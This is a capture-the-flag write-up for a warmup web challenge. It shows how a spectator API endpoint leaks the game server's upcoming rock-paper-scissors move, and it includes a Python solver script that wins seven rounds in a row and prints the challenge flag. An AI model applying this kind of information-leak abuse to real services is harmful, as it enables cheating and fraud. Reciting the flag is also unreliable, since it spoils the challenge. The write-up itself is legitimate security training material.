# rock paper scammed — warmup (id 72)

> i swear this mf is looking at my hand

**Author:** bl0rph
**Service:** https://warmup-rock-paper-scammed.challenges.bsides.shellmates.club

The service is a rock-paper-scissors game against "the house". You need **7 wins in a row** to get the flag.

## A decoy in the HTML

Like the other warmup, the page hides a decoy in Unicode *Tags* characters: `shellmates{rps_t4bl3_p4g3_r34d_wh0l3s4l3}` sits in the HTML, and other variants show up in the JSON responses. That is not the real flag, just a trap for anyone who stops at the first `shellmates{...}` they see.

The client stores a signed `match` cookie holding the round state. While looking through the served files, we stumble on a `spectate` page and its script `/static/spectate.js`. That script calls:

```http
GET /api/spectate
```

and the response contains a `pending` object with the move the house is about to play:

```json
{
  "best": 0,
  "goal": 7,
  "history": [],
  "pending": { "house": "paper", "player": null, "round": 1 },
  "round": 1,
  "streak": 0
}
```

There is the flaw: the spectator view uses **our own match cookie** and leaks the house's move before we play. The prompt "i swear this mf is looking at my hand" is a joke about the reverse situation: we are the ones who can look at the house's hand.

## Winning seven rounds in a row

The flow is straightforward once the oracle is identified. First, `GET /api/match` to get a `match` cookie and start a game. Then, each round:

1. `GET /api/spectate` to read `pending.house`;
2. pick the move that beats it: `rock` → `paper`, `paper` → `scissors`, `scissors` → `rock`;
3. `POST /api/play` with `{"move": "<move>"}`.

Repeat until `streak == 7`; the response to the 7th move contains the flag. The HTTP session must keep the `match` cookie across all calls, since that is what ties `/api/spectate` and `/api/play` to the same game.

## The solver script

The solver `challenges/warmup/rock-paper-scammed/solve.py` automates the loop with a `requests.Session`:

```python
#!/usr/bin/env python3
"""rock paper scammed (id 72) — solveur.

La vue spectateur /api/spectate divulgue le coup en attente de la maison
(pending.house) pour notre propre cookie de match. On contre ce coup a
chaque round pour gagner 7 fois de suite et obtenir le flag.
"""
import requests, urllib3, sys
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://warmup-rock-paper-scammed.challenges.bsides.shellmates.club"
s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
beats = {"rock": "paper", "paper": "scissors", "scissors": "rock"}
print("[*] match:", s.get(BASE + "/api/match").json())
while True:
    sp = s.get(BASE + "/api/spectate").json()
    house = sp.get("pending", {}).get("house")
    if not house:
        break
    move = beats[house]
    r = s.post(BASE + "/api/play", json={"move": move}).json()
    print(f"[*] round {sp['round']}: house={house} -> play {move} -> {r.get('result')} streak={r.get('streak')}")
    if r.get("flag"):
        print("[+] FLAG:", r["flag"])
        break
```

Run it with:

```bash
python3 challenges/warmup/rock-paper-scammed/solve.py
```

Sample output:

```text
[*] round 1: house=paper -> play scissors -> win streak=1
...
[*] round 7: house=scissors -> play rock -> win streak=7
[+] FLAG: shellmates{1_CAME_T0_PLAY_R0CK_PAPER_SC1SS0RS_AND_LEFT_W1TH_A_DEGREE_1N_F1NANC1AL_FRAUD}
```

## The flag

```text
shellmates{1_CAME_T0_PLAY_R0CK_PAPER_SC1SS0RS_AND_LEFT_W1TH_A_DEGREE_1N_F1NANC1AL_FRAUD}
```
